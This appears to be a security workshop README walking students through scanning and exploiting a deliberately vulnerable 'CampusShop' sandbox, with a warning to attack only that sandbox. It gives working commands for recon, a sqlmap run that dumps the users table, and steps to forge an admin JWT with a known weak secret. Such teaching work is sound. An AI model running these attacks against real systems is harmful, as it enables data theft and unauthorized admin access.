# 🔧 The pentester's toolbox — CampusShop edition

> ⚠ **Only attack the CampusShop sandbox or your own local copy.** Never scan systems you don't own
> (decree-law 2022-54, art. 16 in Tunisia — and everywhere else). All data here is fake.

## Open your toolbox (zero installation)
1. Repo page → **Code → Codespaces → Create codespace** → wait ~1 minute.
2. Every tool is already installed: nmap, gobuster, sqlmap, nikto, gitleaks, semgrep.
3. Open a terminal (bottom panel) and paste the commands below.

`URL` = the sandbox link from the session (or `http://localhost:3001` for your local copy).

## One command · the whole chain
From the repo root (the Codespaces terminal):

```bash
bash tools/scan.sh --fast     # five fast tools, ~90 s, writes report-fast.md
bash tools/scan.sh            # adds sqlmap + nikto, a few minutes, writes report.md
```

ZAP needs a browser engine, so it runs in the cloud report (Actions → Workshop scan). The single-tool commands below are for learning what each phase does.

---

## Phase 1 · DISCOVER — *know what is running*

### nmap — ports and banners
```bash
nmap -Pn -sV --script http-title,http-methods -p 80,443 campusshop-sandbox.onrender.com
```
**Expect:** only 80/443 open. The cloud hides the network — so the battlefield is the web app itself.

### gobuster — hidden endpoints (the wordlist is your vocabulary)
```bash
gobuster dir -u $URL \
  -w pfe-security-workshop/pfe-security-workshop/tools/wordlists/web-paths.txt \
  -t 5 --no-error --exclude-length 450
```
**Expect:** `api/debug/env` (200: dumps 4.7 KB of secrets) and `api/admin/users` (401: exists but locked — "exists, locked" is information too).
**Why `--exclude-length 450`?** The sandbox serves its SPA (450 bytes) for unknown paths, so every miss returns 200 and gobuster would abort as a wildcard. On your own app, exclude your fallback page's length instead.

---

## Phase 2 · SCAN — *the robots sweep*

### nikto — known server and config issues
```bash
nikto -h $URL
```
**Expect:** missing security headers, the debug endpoint, cookie flags.

### ZAP — the full web scan (already run online)
Repo → **Actions → Workshop scan → Run workflow** — the summary contains npm audit, gitleaks, semgrep, nmap, gobuster, sqlmap, nikto and the ZAP baseline, side by side.

---

## Phase 3 · EXPLOIT — *the tool automates what you typed by hand*

### sqlmap — the injection from demo 1-2, automated
```bash
sqlmap -u "$URL/api/products?q=lamp" --batch --technique=UE --dump -T users
```
**Expect:** the users table, dumped. Compare with what you did manually: same bug, one command.

### jwt.io — forge the admin token (browser, no install)
Login as alice → DevTools → Application → Local Storage → copy `token` → paste on **jwt.io** →
secret box: `secret123` → payload: `{ "id": 1, "username": "admin", "role": "admin" }` → jwt.io re-signs →
copy the new token into Local Storage → reload → the Admin UI opens.
(CLI alternative: `jwt_tool` — install from github.com/ticarpi/jwt_tool)

---

## Phase 4 · SECRETS — *what should never be public*

### gitleaks — committed secrets
```bash
gitleaks dir . --no-banner
```
**Expect:** the planted FAKE keys (demo 6). On a real project: every hit → rotate immediately.

### semgrep — dangerous code patterns
```bash
semgrep scan --config p/expressjs --metrics=off pfe-security-workshop/pfe-security-workshop/app/backend
```
**Expect:** the string-built SQL, the wildcard CORS, the debug endpoint.

---

## The lesson, in one line
**Machines find the surface. You find the logic.** Every tool above finds symptoms;
the questions *"who owns this data? who should be allowed here?"* are still yours.
